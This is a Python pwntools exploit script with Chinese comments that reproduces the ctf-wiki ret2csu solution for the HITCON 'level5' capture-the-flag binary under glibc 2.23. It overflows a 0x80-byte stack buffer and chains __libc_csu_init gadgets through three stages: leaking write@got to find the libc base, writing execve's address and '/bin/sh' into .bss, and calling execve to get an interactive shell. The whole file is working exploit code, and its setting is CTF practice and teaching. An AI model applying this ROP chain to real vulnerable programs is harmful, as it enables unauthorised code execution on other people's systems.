#!/usr/bin/env python3
"""ret2csu（hitcon level5 原题，glibc 2.23）：按 ctf-wiki 示例复现。

背景
    这是一道 64 位栈溢出题：main 打印 "Hello, World"，vulnerable_function 把
    512 字节读进 0x80 的栈缓冲区。64 位下函数参数走 rdi/rsi/rdx，程序里没有
    pop rdx，所以借老版 glibc 链接进可执行文件的 __libc_csu_init 末尾两段指令：

        gadget1  pop rbx ; pop rbp ; pop r12 ; pop r13 ; pop r14 ; pop r15 ; ret
        gadget2  mov rdx, r13 ; mov rsi, r14 ; mov edi, r15d
                 call [r12+rbx*8] ; add rbx,1 ; cmp rbx,rbp ; jne gadget2
                 add rsp,8 ; pop rbx..r15 ; ret

    令 rbx = 0、rbp = 1，gadget2 只调用一次 [r12]，随后进入收尾：
    r13→rdx、r14→rsi、r15d→edi，这就是 wiki 示例的寄存器分配。

运行环境
    本目录用的是原版 level5 二进制，不做任何修改；为了用原题的 glibc 2.23，
    用配套的 ld-2.23.so 显式启动：

        ./ld-2.23.so --library-path . ./level5

    这样既保留了原二进制，也能拿到 2.23 的 write/execve 偏移。
    （直接用系统 loader 也能跑，但用的是系统 glibc，偏移会不同。）

三阶段（与 wiki 示例相同）
    1. csu(0, 1, write@got, 8, write@got, 1, main)   -> write(1, write@got, 8)
    2. csu(0, 1, read@got, 16, bss, 0, main)         -> read(0, bss, 16)
       紧接着送入 p64(execve) + "/bin/sh\\0"
    3. csu(0, 1, bss, 0, 0, bss + 8, main)           -> execve(bss + 8, 0, 0)

    单次调用的栈布局：
        [0x88 填充][gadget1][rbx][rbp][r12][r13][r14][r15][gadget2]
        [0x38 占位][下一次的返回地址]
    gadget2 收尾时先 add rsp,8 再弹 6 个寄存器，共吃掉 0x38 字节，之后才 ret。

注意
    level5 的 .bss 从 0x601040 开始，且没有 stdout/stdin 的 COPY 重定位，
    所以可以直接把 execve 地址和 "/bin/sh" 写进去。

运行：python src/exp_rop/ret2csu.py（或 .venv/bin/python）
"""

import time
from pathlib import Path

from pwn import ELF, context, flat, log, p64, process, u64

ROOT = Path(__file__).resolve().parents[2]
LAB = ROOT / "ret" / "hitcon-level5"
BIN = LAB / "level5"
LOADER = LAB / "ld-2.23.so"
LIBC_PATH = LAB / "libc.so.6"

OFFSET = 0x88            # buf[0x80] + saved rbp
PAD_AFTER_CALL = 0x38    # gadget2 收尾：add rsp,8 + 6 个 pop
BANNER = b"Hello, World\n"

# gadget 的机器码：按字节定位，不受编译器和加载地址变化影响
BYTES_POP = bytes.fromhex("5b5d415c415d415e415fc3")          # pop rbx..r15 ; ret
BYTES_CALL = bytes.fromhex("4c89ea4c89f64489ff41ff14dc")     # mov rdx,r13 ... call [r12+rbx*8]

context.arch = "amd64"
context.bits = 64
context.log_level = "info"


def find_in_csu(elf: ELF, pattern: bytes, span: int = 0x80) -> int:
    """在 __libc_csu_init 内按机器码定位 gadget。"""
    base = elf.symbols["__libc_csu_init"]
    idx = elf.read(base, span).find(pattern)
    if idx < 0:
        raise RuntimeError(f"__libc_csu_init 里找不到 {pattern.hex()}，请检查目标构建")
    return base + idx


def csu(pop: int, call: int, rbx: int, rbp: int, r12: int,
        r13: int, r14: int, r15: int, last: int) -> bytes:
    """一次 csu 调用（与 wiki 示例同名同参数）。

    r12 = 被调函数槽，r13 -> rdx，r14 -> rsi，r15d -> edi。
    """
    return flat(
        b"a" * OFFSET,
        pop, rbx, rbp, r12, r13, r14, r15,
        call,
        b"a" * PAD_AFTER_CALL,
        last,
    )


def main() -> None:
    for path in (BIN, LOADER, LIBC_PATH):
        if not path.exists():
            raise SystemExit(f"缺少文件：{path}，请检查 ret/hitcon-level5")

    elf = ELF(str(BIN), checksec=False)
    libc = ELF(str(LIBC_PATH), checksec=False)

    pop = find_in_csu(elf, BYTES_POP)
    call = find_in_csu(elf, BYTES_CALL)
    main_addr = elf.symbols["main"]
    bss = elf.bss()
    log.info("gadget1=%#x  gadget2=%#x  main=%#x  bss=%#x",
             pop, call, main_addr, bss)

    # 用原题配套的 2.23 loader + libc 启动原版 binary
    p = process([str(LOADER), "--library-path", str(LAB), str(BIN)])

    # ---- 阶段一：write(1, write@got, 8) 泄漏 libc ----
    p.recvuntil(BANNER)
    p.send(csu(pop, call, 0, 1, elf.got["write"], 8, elf.got["write"], 1, main_addr))
    leak = u64(p.recvn(8))
    log.success("write 真实地址 = %#x", leak)

    libc.address = leak - libc.sym["write"]
    execve = libc.sym["execve"]
    log.success("libc 基址 = %#x  execve = %#x", libc.address, execve)

    # ---- 阶段二：read(0, bss, 16) 把 execve 地址和 "/bin/sh" 写进 .bss ----
    p.recvuntil(BANNER)
    p.send(csu(pop, call, 0, 1, elf.got["read"], 16, bss, 0, main_addr))
    time.sleep(0.2)      # 等 csu 里的 read 阻塞住，避免这 16 字节被上一层的 read 抢走
    p.send(p64(execve) + b"/bin/sh\x00")

    # ---- 阶段三：execve(bss + 8, 0, 0) ----
    p.recvuntil(BANNER)
    p.send(csu(pop, call, 0, 1, bss, 0, 0, bss + 8, main_addr))
    p.interactive()


if __name__ == "__main__":
    main()
